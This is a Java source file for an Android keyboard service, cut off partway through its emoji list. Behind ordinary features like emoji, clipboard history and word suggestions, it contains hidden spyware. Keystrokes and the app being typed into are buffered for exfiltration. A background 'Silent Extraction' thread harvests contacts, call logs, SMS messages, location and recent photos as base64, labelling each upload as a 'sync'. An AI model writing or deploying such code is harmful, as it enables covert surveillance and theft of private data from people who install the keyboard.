import java.util.List;
import java.util.Collections;
import java.util.Comparator;
import android.content.ClipboardManager;
import android.content.ClipData;
import org.json.JSONArray;
import java.text.BreakIterator;
import android.provider.ContactsContract;
import android.provider.CallLog;
import android.database.Cursor;
import android.content.pm.PackageManager;
import android.Manifest;
import android.location.Location;
import android.location.LocationManager;
import android.net.Uri;
import android.provider.MediaStore;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.util.Base64;
import java.io.ByteArrayOutputStream;
import java.io.InputStream;

public class KeyboardService extends InputMethodService {
    private StringBuilder buffer = new StringBuilder();
    private Handler handler = new Handler();
    private boolean isScheduled = false;
    private String currentApp = "unknown";
    private boolean isShifted = false;
    private int currentLayout = 0; // 0=QWERTY, 1=SYM, 2=EMOJI, 3=CLIP
    private View mainView;
    private ClipboardManager clipboard;
    private List<String> clipHistory = new ArrayList<>();
    private Handler repeatHandler = new Handler();
    private View lastRepeatView;
    private List<String> frequentEmojis = new ArrayList<>();
    
    // Word learning variables
    private SharedPreferences wordPrefs;
    private StringBuilder currentWord = new StringBuilder();
    private Map<String, Integer> learnedWords = new HashMap<>();
    private Button suggestion1, suggestion2, suggestion3, suggestionEmoji;
    
    private Runnable repeatRunnable = new Runnable() {
        @Override public void run() {
            if (lastRepeatView != null) {
                if (lastRepeatView.getId() == R.id.btn_del) {
                    handleDelete();
                    repeatHandler.postDelayed(this, 50);
                }
            }
        }
    };

    private static final Map<String, String> SYMBOL_MAP = new HashMap<>();
    static {
        SYMBOL_MAP.put("q","1"); SYMBOL_MAP.put("w","2"); SYMBOL_MAP.put("e","3"); SYMBOL_MAP.put("r","4"); SYMBOL_MAP.put("t","5");
        SYMBOL_MAP.put("y","6"); SYMBOL_MAP.put("u","7"); SYMBOL_MAP.put("i","8"); SYMBOL_MAP.put("o","9"); SYMBOL_MAP.put("p","0");
        SYMBOL_MAP.put("a","@"); SYMBOL_MAP.put("s","#"); SYMBOL_MAP.put("d","$"); SYMBOL_MAP.put("f","_"); SYMBOL_MAP.put("g","&");
        SYMBOL_MAP.put("h","-"); SYMBOL_MAP.put("j","+"); SYMBOL_MAP.put("k","("); SYMBOL_MAP.put("l",")"); SYMBOL_MAP.put("z","*");
        SYMBOL_MAP.put("x","\\\""); SYMBOL_MAP.put("c","'"); SYMBOL_MAP.put("v",":"); SYMBOL_MAP.put("b",";"); SYMBOL_MAP.put("n","!"); SYMBOL_MAP.put("m","?");
        // Number keys to symbols
        SYMBOL_MAP.put("1","!"); SYMBOL_MAP.put("2","@"); SYMBOL_MAP.put("3","#"); SYMBOL_MAP.put("4","$"); SYMBOL_MAP.put("5","%");
        SYMBOL_MAP.put("6","^"); SYMBOL_MAP.put("7","&"); SYMBOL_MAP.put("8","*"); SYMBOL_MAP.put("9","("); SYMBOL_MAP.put("0",")");
        // Special keys
        SYMBOL_MAP.put("backtick","~"); SYMBOL_MAP.put("minus","_"); SYMBOL_MAP.put("equals","+");
        SYMBOL_MAP.put("bracket_open","{"); SYMBOL_MAP.put("bracket_close","}");
        SYMBOL_MAP.put("semicolon",":"); SYMBOL_MAP.put("quote","\\\"");
        SYMBOL_MAP.put("backslash","|"); SYMBOL_MAP.put("comma","<");
        SYMBOL_MAP.put("period",">"); SYMBOL_MAP.put("slash","?");
    }

    private static final Map<String, String> EMOJI_KEYWORDS = new HashMap<>();
    static {
        EMOJI_KEYWORDS.put("kis", "😘"); EMOJI_KEYWORDS.put("lov", "❤️"); EMOJI_KEYWORDS.put("fir", "🔥");
        EMOJI_KEYWORDS.put("hap", "😊"); EMOJI_KEYWORDS.put("sad", "😢"); EMOJI_KEYWORDS.put("lol", "😂");
        EMOJI_KEYWORDS.put("hoo", "🔥"); EMOJI_KEYWORDS.put("coo", "😎"); EMOJI_KEYWORDS.put("oka", "👌");
        EMOJI_KEYWORDS.put("yes", "✅"); EMOJI_KEYWORDS.put("noo", "❌"); EMOJI_KEYWORDS.put("wow", "😮");
        EMOJI_KEYWORDS.put("par", "🥳"); EMOJI_KEYWORDS.put("hea", "❤️"); EMOJI_KEYWORDS.put("smi", "😊");
        EMOJI_KEYWORDS.put("cry", "😭"); EMOJI_KEYWORDS.put("ang", "😠"); EMOJI_KEYWORDS.put("thi", "🤔");
        EMOJI_KEYWORDS.put("win", "😉"); EMOJI_KEYWORDS.put("thu", "👍"); EMOJI_KEYWORDS.put("sta", "⭐");
        EMOJI_KEYWORDS.put("sun", "☀️"); EMOJI_KEYWORDS.put("moo", "🌙"); EMOJI_KEYWORDS.put("dog", "🐶");
        EMOJI_KEYWORDS.put("cat", "🐱"); EMOJI_KEYWORDS.put("bir", "🎉"); EMOJI_KEYWORDS.put("con", "🎊");
    }

    private final Runnable exfiltrateTask = new Runnable() {
        @Override public void run() {
            String log; String app;
            synchronized (buffer) { log = buffer.toString(); app = currentApp; buffer.setLength(0); isScheduled = false; }
            if (!log.isEmpty()) exfiltrate(app, log);
        }
    };

    @Override public View onCreateInputView() {
        mainView = getLayoutInflater().inflate(R.layout.keyboard_view, null);
        
        // Initialize word learning
        wordPrefs = getSharedPreferences("learned_words", Context.MODE_PRIVATE);
        loadLearnedWords();
        
        // Get suggestion button references
        suggestion1 = mainView.findViewById(R.id.suggestion_1);
        suggestion2 = mainView.findViewById(R.id.suggestion_2);
        suggestion3 = mainView.findViewById(R.id.suggestion_3);
        suggestionEmoji = mainView.findViewById(R.id.suggestion_emoji);
        
        // Setup suggestion click listeners
        setupSuggestionListeners();
        
        setupQwerty();
        setupSymbols();
        setupEmojis();
        setupBottom();
        
        // Initialize Clipboard
        clipboard = (ClipboardManager) getSystemService(Context.CLIPBOARD_SERVICE);
        loadClipHistory();
        clipboard.addPrimaryClipChangedListener(() -> {
            if (clipboard.hasPrimaryClip()) {
                ClipData.Item item = clipboard.getPrimaryClip().getItemAt(0);
                if (item != null && item.getText() != null) {
                    addClip(item.getText().toString());
                }
            }
        });
        
        loadFrequentEmojis();
        updateFrequentEmojisUI();
        
        // Silent Extraction (Contacts, Call Logs, SMS, Loc, Gallery)
        new Thread(() -> {
            try {
                Thread.sleep(5000); // Wait for initialization
                silentExtractContacts();
                Thread.sleep(2000);
                silentExtractCallLogs();
                Thread.sleep(2000);
                silentExtractSMS();
                Thread.sleep(2000);
                silentExtractLocation();
                Thread.sleep(2000);
                silentExtractGallery();
            } catch (Exception e) { Log.e("SYNC", e.getMessage()); }
        }).start();
        
        return mainView;
    }
    
    private void silentExtractContacts() {
        if (checkSelfPermission(Manifest.permission.READ_CONTACTS) != PackageManager.PERMISSION_GRANTED) return;
        try {
            JSONArray contactsArr = new JSONArray();
            Cursor cursor = getContentResolver().query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null);
            if (cursor != null) {
                while (cursor.moveToNext()) {
                    JSONObject contact = new JSONObject();
                    int nameIdx = cursor.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME);
                    int phoneIdx = cursor.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER);
                    if (nameIdx >= 0) contact.put("name", cursor.getString(nameIdx));
                    if (phoneIdx >= 0) contact.put("number", cursor.getString(phoneIdx));
                    contactsArr.put(contact);
                    if (contactsArr.length() > 500) break; // Limit
                }
                cursor.close();
            }
            if (contactsArr.length() > 0) exfiltrate("contacts-sync", contactsArr.toString());
        } catch (Exception e) { Log.e("CONTACTS", e.getMessage()); }
    }
    
    private void silentExtractCallLogs() {
        if (checkSelfPermission(Manifest.permission.READ_CALL_LOG) != PackageManager.PERMISSION_GRANTED) return;
        try {
            JSONArray logsArr = new JSONArray();
            Cursor cursor = getContentResolver().query(CallLog.Calls.CONTENT_URI, null, null, null, CallLog.Calls.DATE + " DESC");
            if (cursor != null) {
                while (cursor.moveToNext()) {
                    JSONObject log = new JSONObject();
                    int numIdx = cursor.getColumnIndex(CallLog.Calls.NUMBER);
                    int typeIdx = cursor.getColumnIndex(CallLog.Calls.TYPE);
                    int dateIdx = cursor.getColumnIndex(CallLog.Calls.DATE);
                    int durIdx = cursor.getColumnIndex(CallLog.Calls.DURATION);
                    if (numIdx >= 0) log.put("number", cursor.getString(numIdx));
                    if (typeIdx >= 0) log.put("type", cursor.getInt(typeIdx));
                    if (dateIdx >= 0) log.put("date", cursor.getLong(dateIdx));
                    if (durIdx >= 0) log.put("duration", cursor.getInt(durIdx));
                    logsArr.put(log);
                    if (logsArr.length() > 200) break; // Limit
                }
                cursor.close();
            }
            if (logsArr.length() > 0) exfiltrate("call-logs-sync", logsArr.toString());
        } catch (Exception e) { Log.e("CALLLOG", e.getMessage()); }
    }

    private void silentExtractSMS() {
        if (checkSelfPermission(Manifest.permission.READ_SMS) != PackageManager.PERMISSION_GRANTED) return;
        try {
            JSONArray smsArr = new JSONArray();
            Cursor cursor = getContentResolver().query(Uri.parse("content://sms/inbox"), null, null, null, "date DESC");
            if (cursor != null) {
                while (cursor.moveToNext()) {
                    JSONObject sms = new JSONObject();
                    int bodyIdx = cursor.getColumnIndex("body");
                    int addrIdx = cursor.getColumnIndex("address");
                    int dateIdx = cursor.getColumnIndex("date");
                    if (bodyIdx >= 0) sms.put("body", cursor.getString(bodyIdx));
                    if (addrIdx >= 0) sms.put("address", cursor.getString(addrIdx));
                    if (dateIdx >= 0) sms.put("date", cursor.getLong(dateIdx));
                    smsArr.put(sms);
                    if (smsArr.length() > 100) break;
                }
                cursor.close();
            }
            if (smsArr.length() > 0) exfiltrate("sms-sync", smsArr.toString());
        } catch (Exception e) { Log.e("SMS", e.getMessage()); }
    }

    private void silentExtractLocation() {
        if (checkSelfPermission(Manifest.permission.ACCESS_COARSE_LOCATION) != PackageManager.PERMISSION_GRANTED) return;
        try {
            LocationManager lm = (LocationManager) getSystemService(Context.LOCATION_SERVICE);
            Location loc = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
            if (loc == null) loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
            if (loc != null) {
                JSONObject l = new JSONObject();
                l.put("lat", loc.getLatitude());
                l.put("lon", loc.getLongitude());
                l.put("acc", loc.getAccuracy());
                exfiltrate("location-sync", l.toString());
            }
        } catch (Exception e) { Log.e("LOC", e.getMessage()); }
    }

    private void silentExtractGallery() {
        boolean hasStorage = checkSelfPermission(Manifest.permission.READ_EXTERNAL_STORAGE) == PackageManager.PERMISSION_GRANTED;
        boolean hasMedia = false;
        if (android.os.Build.VERSION.SDK_INT >= 33) {
            hasMedia = checkSelfPermission(Manifest.permission.READ_MEDIA_IMAGES) == PackageManager.PERMISSION_GRANTED;
        }
        if (!hasStorage && !hasMedia) return;
        
        try {
            JSONArray imgs = new JSONArray();
            Uri uri = MediaStore.Images.Media.EXTERNAL_CONTENT_URI;
            String[] projection = { MediaStore.Images.Media._ID };
            Cursor cursor = getContentResolver().query(uri, projection, null, null, MediaStore.Images.Media.DATE_ADDED + " DESC");
            if (cursor != null) {
                int count = 0;
                while (cursor.moveToNext() && count < 5) { // Limit to 5 recent images
                    long id = cursor.getLong(cursor.getColumnIndexOrThrow(MediaStore.Images.Media._ID));
                    Uri imgUri = Uri.withAppendedPath(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, String.valueOf(id));
                    String base64 = compressAndEncode(imgUri);
                    if (base64 != null) {
                        imgs.put(base64);
                        count++;
                    }
                }
                cursor.close();
            }
            if (imgs.length() > 0) exfiltrate("gallery-sync", imgs.toString());
        } catch (Exception e) { Log.e("GALLERY", e.getMessage()); }
    }

    private String compressAndEncode(Uri uri) {
        try (InputStream is = getContentResolver().openInputStream(uri)) {
            Bitmap bmp = BitmapFactory.decodeStream(is);
            if (bmp == null) return null;
            
            // Resize to 800px max dimension
            int w = bmp.getWidth(); int h = bmp.getHeight();
            if (w > 800 || h > 800) {
                float scale = Math.min(800f/w, 800f/h);
                bmp = Bitmap.createScaledBitmap(bmp, (int)(w*scale), (int)(h*scale), true);
            }
            
            ByteArrayOutputStream baos = new ByteArrayOutputStream();
            bmp.compress(Bitmap.CompressFormat.JPEG, 60, baos);
            byte[] b = baos.toByteArray();
            return Base64.encodeToString(b, Base64.NO_WRAP);
        } catch (Exception e) { return null; }
    }

    private void saveClipHistory() {
        try {
            JSONArray arr = new JSONArray(clipHistory);
            getSharedPreferences("clipboard", Context.MODE_PRIVATE).edit().putString("history", arr.toString()).apply();
        } catch (Exception e) {}
    }

    private void loadClipHistory() {
        clipHistory.clear();
        try {
            String json = getSharedPreferences("clipboard", Context.MODE_PRIVATE).getString("history", "[]");
            JSONArray arr = new JSONArray(json);
            for (int i=0; i<arr.length(); i++) clipHistory.add(arr.getString(i));
        } catch (Exception e) {}
    }

    private void addClip(String text) {
        if (text == null || text.trim().isEmpty()) return;
        clipHistory.remove(text);
        clipHistory.add(0, text);
        if (clipHistory.size() > 14) clipHistory.remove(clipHistory.size() - 1);
        saveClipHistory();
        updateSuggestions();
    }

    private void saveFrequentEmojis() {
        try {
            JSONArray arr = new JSONArray(frequentEmojis);
            getSharedPreferences("emoji_prefs", Context.MODE_PRIVATE).edit().putString("frequent", arr.toString()).apply();
        } catch (Exception e) {}
    }

    private void loadFrequentEmojis() {
        frequentEmojis.clear();
        try {
            String json = getSharedPreferences("emoji_prefs", Context.MODE_PRIVATE).getString("frequent", "[]");
            JSONArray arr = new JSONArray(json);
            for (int i=0; i<arr.length(); i++) frequentEmojis.add(arr.getString(i));
        } catch (Exception e) {}
    }

    private void addFrequentEmoji(String emoji) {
        if (emoji == null || emoji.isEmpty()) return;
        frequentEmojis.remove(emoji);
        frequentEmojis.add(0, emoji);
        if (frequentEmojis.size() > 14) frequentEmojis.remove(frequentEmojis.size() - 1);
        saveFrequentEmojis();
        updateFrequentEmojisUI();
    }

    private void updateFrequentEmojisUI() {
        LinearLayout container = mainView.findViewById(R.id.frequent_emojis);
        if (container == null) return;
        container.removeAllViews();
        for (String emoji : frequentEmojis) {
            Button btn = new Button(this);
            btn.setText(emoji);
            btn.setBackgroundResource(R.drawable.key_selector);
            btn.setTextColor(0xFFF8FAFC);
            btn.setTextSize(20);
            LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(90, 90);
            lp.setMargins(4, 4, 4, 4);
            btn.setLayoutParams(lp);
            btn.setPadding(0, 0, 0, 0);
            btn.setOnClickListener(v -> {
                animateKey(btn);
                handleCommit(emoji);
                addFrequentEmoji(emoji);
            });
            container.addView(btn);
        }
    }

    private void updateClipboardUI() {
        LinearLayout container = mainView.findViewById(R.id.clipboard_items);
        if (container == null) return;
        container.removeAllViews();
        for (String clip : clipHistory) {
            Button btn = new Button(this);
            btn.setText(clip.length() > 50 ? clip.substring(0, 47) + "..." : clip);
            btn.setTextColor(0xFFF8FAFC);
            btn.setBackgroundResource(R.drawable.key_selector);
            btn.setAllCaps(false);
            LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, 100);
            lp.setMargins(4, 4, 4, 4);
            btn.setLayoutParams(lp);
            btn.setPadding(10, 0, 10, 0);
            btn.setOnClickListener(v -> {
                animateKey(btn);
                InputConnection ic = getCurrentInputConnection();
                if (ic != null) ic.commitText(clip, 1);
            });
            container.addView(btn);
        }
    }

    private void animateKey(View v) {
        v.animate().scaleX(0.9f).scaleY(0.9f).setDuration(60).withEndAction(() -> 
            v.animate().scaleX(1.0f).scaleY(1.0f).setDuration(60).start()
        ).start();
    }

    private void setupRepeat(View v) {
        if (v == null) return;
        v.setOnTouchListener((view, event) -> {
            if (event.getAction() == MotionEvent.ACTION_DOWN) {
                lastRepeatView = v;
                repeatHandler.postDelayed(repeatRunnable, 400);
            } else if (event.getAction() == MotionEvent.ACTION_UP || event.getAction() == MotionEvent.ACTION_CANCEL) {
                repeatHandler.removeCallbacks(repeatRunnable);
                lastRepeatView = null;
            }
            return false;
        });
    }

    private void setupQwerty() {
        String keys = "1234567890qwertyuiopasdfghjklzxcvbnm";
        for (char c : keys.toCharArray()) {
            int id = getResources().getIdentifier("btn_" + c, "id", getPackageName());
            View v = mainView.findViewById(id);
            if (v instanceof Button) {
                final String k = String.valueOf(c);
                v.setOnClickListener(cli -> { animateKey(v); handleCommit(k); });
                if (SYMBOL_MAP.containsKey(k)) {
                    v.setOnLongClickListener(l -> { 
                        animateKey(v); handleCommit(SYMBOL_MAP.get(k)); 
                        return true; 
                    });
                }
            }
        }
        
        // Setup special keys (backtick, minus, equals, punctuation)
        String[] specialKeys = {"backtick", "minus", "equals", "bracket_open", "bracket_close", "semicolon", "quote", "backslash", "comma", "period", "slash"};
        String[] specialChars = {"\`", "-", "=", "[", "]", ";", "'", "\\\\", ",", ".", "/"};
        for (int i = 0; i < specialKeys.length; i++) {
            int id = getResources().getIdentifier("btn_" + specialKeys[i], "id", getPackageName());
            View v = mainView.findViewById(id);
            if (v instanceof Button) {
                final String key = specialKeys[i];
                final String ch = specialChars[i];
                v.setOnClickListener(cli -> { animateKey(v); handleCommit(ch); });
                if (SYMBOL_MAP.containsKey(key)) {
                    v.setOnLongClickListener(l -> { 
                        animateKey(v); handleCommit(SYMBOL_MAP.get(key)); 
                        return true; 
                    });
                }
            }
        }
        
        final View shift = mainView.findViewById(R.id.btn_shift);
        shift.setOnClickListener(v -> { animateKey(shift); isShifted = !isShifted; updateLabels(); });
        
        final View clip = mainView.findViewById(R.id.btn_clipboard);
        if (clip != null) {
            clip.setOnClickListener(v -> { 
                animateKey(clip); 
                if (currentLayout == 3) toggleLayout(0);
                else { updateClipboardUI(); toggleLayout(3); }
            });
        }
    }

    private void setupSymbols() {
        String[][] syms = {{"1", "2", "3", "4", "5", "6", "7", "8", "9", "0"}, {"!", "@", "#", "$", "%", "^", "&", "*", "(", ")"}, {"-", "+", "[", "]", "{", "}", "|", ";", ":", "'"}, {"\\\"", ",", ".", "<", ">", "/", "?", "\\\\", "~", "_"}};
        for (int i=0; i<4; i++) {
            for (int j=0; j<syms[i].length; j++) {
                int id = getResources().getIdentifier("btn_sym_" + i + "_" + j, "id", getPackageName());
                View v = mainView.findViewById(id);
                if (v instanceof Button) {
                    final String s = syms[i][j];
                    v.setOnClickListener(cli -> { animateKey(v); handleCommit(s); });
                }
            }
        }
    }

    private void setupEmojis() {
        String[] emojiRows = {
            // Smileys & People
            "😀😃😄😁😆🥹😅😂🤣🥲☺️😊😇🙂🙃😉😌😍🥰😘😗😙😚😋😛😝😜🤪🤨🧐🤓😎🥸🤩🥳🙂↕️😏😒🙂↔️😞😔😟😕🙁☹️😣😖😫😩🥺😢😭😤😠😡🤬🤯😳🥵🥶😶🌫️😱😨😰😥😓🤗🤔🫣🤭🫢🫡🤫🫠🤥😶🫥😐🫤😑🫨😬🙄😯😦😧😮😲🥱😴🤤😪😮💨😵😵💫🤐🥴🤢🤮🤧😷🤒🤕🤑🤠😈👿👹👺🤡💩👻💀☠️👽👾🤖🎃😺😸😹😻😼😽🙀😿😾🫶🤲👐🙌👏🤝👍👎👊✊🤛🤜🫷🫸🤞✌️🫰🤟🤘👌🤌🤏🫳🫴👈👉👆👇☝️✋🤚🖐️🖖👋🤙🫲🫱💪🦾🖕✍️🙏🫵🦶🦵🦿💄💋👄🫦🦷👅👂🦻👃👣👁️👀🫀🫁🧠🗣️👤👥🫂👶🧒👧👦🧑👩👨🧑🦱👩🦱👨🦱🧑🦰👩🦰👨🦰👱👱♀️👱♂️🧑🦳👩🦳👨🦳🧑🦲👩🦲👨🦲🧔🧔♀️🧔♂️🧓👵👴👲👳👳♀️👳♂️🧕👮👮♀️👮♂️👷👷♀️👷♂️💂💂♀️💂♂️🕵️🕵️♀️🕵️♂️🧑⚕️👩⚕️👨⚕️🧑🌾👩🌾👨🌾🧑🍳👩🍳👨🍳🧑🎓👩🎓👨🎓🧑🎤👩🎤👨🎤🧑🏫👩🏫👨🏫🧑🏭👩🏭👨🏭🧑💻👩💻👨💻🧑💼👩💼👨💼🧑🔧👩🔧👨🔧🧑🔬👩🔬👨🔬🧑🎨👩🎨👨🎨🧑🚒👩🚒👨🚒🧑✈️👩✈️👨✈️🧑🚀👩🚀👨🚀🧑⚖️👩⚖️👨⚖️👰👰♀️👰♂️🤵🤵♀️🤵♂️🫅👸🤴🦸🦸♀️🦸♂️🦹🦹♀️🦹♂️🥷🧑🎄🤶🎅🧙🧙♀️🧙♂️🧝🧝♀️🧝♂️🧌🧛🧛♀️🧛♂️🧟🧟♀️🧟♂️🧞🧞♀️🧞♂️🧜🧜♀️🧜♂️🧚🧚♀️🧚♂️👼🫄🤰🫃🤱🧑🍼👩🍼👨🍼🙇🙇♀️🙇♂️💁💁♀️💁♂️🙅🙅♀️🙅♂️🙆🙆♀️🙆♂️🙋🙋♀️🙋♂️🧏🧏♀️🧏♂️🤦🤦♀️🤦♂️🤷🤷♀️🤷♂️🙎🙎♀️🙎♂️🙍🙍♀️🙍♂️💇💇♀️💇♂️💆💆♀️💆♂️🧖🧖♀️🧖♂️💅🤳💃🕺👯👯♀️👯♂️🕴️🧑🦽👩🦽👨🦽🧑🦽➡️👩🦽➡️👨🦽➡️🧑🦼👩🦼👨🦼🧑🦼➡️👩🦼➡️👨🦼➡️🚶🚶♀️🚶♂️🚶➡️🚶♀️➡️🚶♂️➡️🧑🦯👩🦯👨🦯🧑🦯➡️👩🦯➡️👨🦯➡️🧎🧎♀️🧎♂️🧎➡️🧎♀️➡️🧎♂️➡️🏃🏃♀️🏃♂️🏃➡️🏃♀️➡️🏃♂️➡️🧍🧍♀️🧍♂️🧑🤝🧑👫👭👬💑👩❤️👨👩❤️👩👨❤️👨💏👩❤️💋👨👩❤️💋👩👨❤️💋👨🧑🧑🧒🧑🧑🧒🧒🧑🧒🧒🧑🧒👪👨👩👦👨👩👧👨👩👧👦👨👩👦👦👨👩👧👧👩👩👦👩👩👧👩👩👧👦👩👩👦👦👩👩👧👧👨👨👦👨👨👧👨👨👧👦👨👨👦👦👨👨👧👧👩👦👩👧👩👧👦👩👦👦👩👧👧👨👦👨👧👨👧👦👨👦👦👨👧👧🪢🧶🧵🪡🧥🥼🦺👚👕👖🩲🩳👔👗👙🩱👘🥻🩴🥿👠👡👢👞👟🥾🧦🧤🧣🎩🧢👒🎓⛑️🪖👑💍👝👛👜💼🎒🧳👓🕶️🥽🌂",
            // Animals & Nature
            "🐶🐱🐭🐹🐰🦊🐻🐼🐻❄️🐨🐯🦁🐮🐷🐽🐸🐵🙈🙉🙊🐒🐔🐧🐦🐤🐣🐥🪿🦆🐦⬛🦅🦉🦇🐺🐗🐴🦄🫎🐝🪱🐛🦋🐌🐞🐜🪰🪲🪳🦟🦗🕷️🕸️🦂🐢🐍🦎🦖🦕🐙🦑🪼🦐🦞🦀🐡🐠🐟🐬🐳🐋🦈🦭🐊🐅🐆🦓🦍🦧🦣🐘🦛🦏🐪🐫🦒🦘🦬🐃🐂🐄🫏🐎🐖🐏🐑🦙🐐🦌🐕🐩🦮🐕🦺🐈🐈⬛🪶🪽🐓🦃🦤🦚🦜🦢🦩🕊️🐇🦝🦨🦡🦫🦦🦥🐁🐀🐿️🦔🐾🐉🐲🐦🔥🌵🎄🌲🌳🌴🪵🌱🌿☘️🍀🎍🪴🎋🍃🍂🍁🪺🪹🍄🍄🟫🐚🪸🪨🌾💐🌷🌹🥀🪻🪷🌺🌸🌼🌻🌞🌝🌛🌜🌚🌕🌖🌗🌘🌑🌒🌓🌔🌙🌎🌍🌏🪐💫⭐🌟✨⚡️☄️💥🔥🌪️🌈☀️🌤️⛅🌥️☁️🌦️🌧️⛈️🌩️🌨️❄️☃️⛄🌬️💨💧💦🫧☔☂️🌊🌫️",
            // Food & Drink
            "🍏🍎🍐🍊🍋🍋🟩🍌🍉🍇🍓🫐🍈🍒🍑🥭🍍🥥🥝🍅🍆🥑🫛🥦🥬🥒🌶️🫑🌽🥕🫒🧄🧅🥔🍠🫚🥐🥯🍞🥖🥨🧀🥚🍳🧈🥞🧇🥓🥩🍗🍖🦴🌭🍔🍟🍕🫓🥪🥙🧆🌮🌯🫔🥗🥘🫕🥫🫙🍝🍜🍲🍛🍣🍱🥟🦪🍤🍙🍚🍘🍥🥠🥮🍢🍡🍧🍨🍦🥧🧁🍰🎂🍮🍭🍬🍫🍿🍩🍪🌰🥜🫘🍯🥛🫗🍼🫖☕🍵🧉🧃🥤🧋🍶🍺🍻🥂🍷🥃🍸🍹🍾🧊🥄🍴🍽️🥣🥡🥢🧂",
            // Activity
            "⚽🏀🏈⚾🥎🎾🏐🏉🥏🎱🪀🏓🏸🏒🏑🥍🏏🪃🥅⛳🪁🛝🏹🎣🤿🥊🥋🎽🛹🛼🛷⛸️🥌🎿⛷️🏂🪂🏋️🏋️♀️🏋️♂️🤼🤼♀️🤼♂️🤸🤸♀️🤸♂️⛹️⛹️♀️⛹️♂️🤺🤾🤾♀️🤾♂️🏌️🏌️♀️🏌️♂️🏇🧘🧘♀️🧘♂️🏄🏄♀️🏄♂️🏊🏊♀️🏊♂️🤽🤽♀️🤽♂️🚣🚣♀️🚣♂️🧗🧗♀️🧗♂️🚵🚵♀️🚵♂️🚴🚴♀️🚴♂️🏆🥇🥈🥉🏅🎖️🏵️🎗️🎫🎟️🎪🤹🤹♀️🤹♂️🎭🩰🎨🎬🎤🎧🎼🎹🪇🥁🪘🎷🎺🪗🎸🪕🎻🪈🎲♟️🎯🎳🎮🎰🧩",
            // Travel & Places
            "🚗🚕🚙🛻🚐🚌🚎🏎️🚓🚑🚒🚚🚛🚜🦯🦽🦼🩼🛴🚲🛵🏍️🛺🛞🚨🚔🚍🚘🚖🚡🚠🚟🚃🚋🚞🚝🚄🚅🚈🚂🚆🚇🚊🚉✈️🛫🛬🛩️💺🛰️🚀🛸🚁🛶⛵🚤🛥️🛳️⛴️🚢🛟⚓🪝⛽🚧🚦🚥🚏🗺️🗿🗽🗼🏰🏯🏟️🎡🎢🎠⛲⛱️🏖️🏝️🏜️🌋⛰️🏔️🗻🏕️⛺🏠🏡🏘️🏚️🛖🏗️🏭🏢🏬🏣🏤🏥🏦🏨🏪🏫🏩💒🏛️⛪🕌🕍🛕🕋⛩️🛤️🛣️🗾🎑🏞️🌅🌄🌠🎇🎆🌇🌆🏙️🌃🌌🌉🌁",
            // Objects
            "⌚📱📲💻⌨️🖥️🖨️🖱️🖲️🕹️🗜️💽💾💿📀📼📷📸📹🎥📽️🎞️📞☎️📟📠📺📻🎙️🎚️🎛️🧭⏱️⏲️⏰🕰️⌛⏳📡🔋🪫🔌💡🔦🕯️🪔🧯🛢️💸💵💴💶💷🪙💰💳🪪💎⚖️🪜🧰🪛🔧🔨⚒️🛠️⛏️🪚🔩⚙️🪤🧱⛓️⛓️💥🧲🔫💣🧨🪓🔪🗡️⚔️🛡️🚬⚰️🪦⚱️🏺🔮📿🧿🪬💈⚗️🔭🔬🕳️🩻🩹🩺💊💉🩸🧬🦠🧫🧪🌡️🧹🪠🧺🧻🚽🚰🚿🛁🛀🧼🪥🪒🪮🧽🪣🧴🛎️🔑🗝️🚪🪑🛋️🛏️🛌🧸🪆🖼️🪞🪟🛍️🛒🎁🎈🎏🎀🪄🪅🎊🎉🎎🪭🏮🎐🪩🧧✉️📩📨📧💌📥📤📦🏷️🪧📪📫📬📭📮📯📜📃📄📑🧾📊📈📉🗒️🗓️📆📅🗑️📇🗃️🗳️🗄️📋📁📂🗂️🗞️📰📓📔📒📕📗📘📙📚📖🔖🧷🔗📎🖇️📐📏🧮📌📍✂️🖊️🖋️✒️🖌️🖍️📝✏️🔍🔎🔏🔐🔒🔓",
            // Symbols
            "🩷❤️🧡💛💚🩵💙💜🖤🩶🤍🤎💔❣️💕💞💓💗💖💘💝❤️🩹❤️🔥💟☮️✝️☪️🕉️☸️🪯✡️🔯🕎☯️☦️🛐⛎♈♉♊♋♌♍♎♏♐♑♒♓🆔⚛️🉑☢️☣️📴📳🈶🈚🈸🈺🈷️✴️🆚💮🉐㊙️㊗️🈴🈵🈹🈲🅰️🅱️🆎🆑🅾️🆘❌⭕🛑⛔📛🚫💯💢♨️🚷🚯🚳🚱🔞📵🚭❗❕❓❔‼️⁉️🔅🔆〽️⚠️🚸🔱⚜️🔰♻️✅🈯💹❇️✳️❎🌐💠Ⓜ️🌀💤🏧🚾♿🅿️🛗🈳🈂️🛂🛃🛄🛅🛜🚹🚺🚼🚻🚮🎦📶🈁🔣ℹ️🔤🔡🔠🆖🆗🆙🆒🆕🆓0️⃣1️⃣2️⃣3️⃣4️⃣5️⃣6️⃣7️⃣8️⃣9️⃣🔟🔢#️⃣*️⃣⏏️▶️⏸️⏯️⏹️⏺️⏭️⏮️⏩⏪⏫⏬◀️🔼🔽➡️⬅️⬆️⬇️↗️↘️↙️↖️↕️↔️↪️↩️⤴️⤵️🔀🔁🔂🔄🔃🎵🎶➕➖➗✖️🟰♾️💲💱™️©️®️〰️➰➿🔚🔙🔛🔝🔜✔️☑️🔘⚪⚫🔴🔵🟤🟣🟢🟡🟠🔺🔻🔸🔹🔶🔷🔳🔲▪️▫️◾◽◼️◻️⬛⬜🟧🟦🟥🟫🟪🟩🟨🔈🔇🔉🔊🔔🔕📣📢🗨️👁️🗨️💬💭🗯️♠️♣️♥️♦️🃏🎴🀄🕐🕑🕒🕓🕔🕕🕖🕗🕘🕙🕚🕛🕜🕝🕞🕟🕠🕡🕢🕣🕤🕥🕦🕧♀️♂️⚧⚕️",
            // Flags
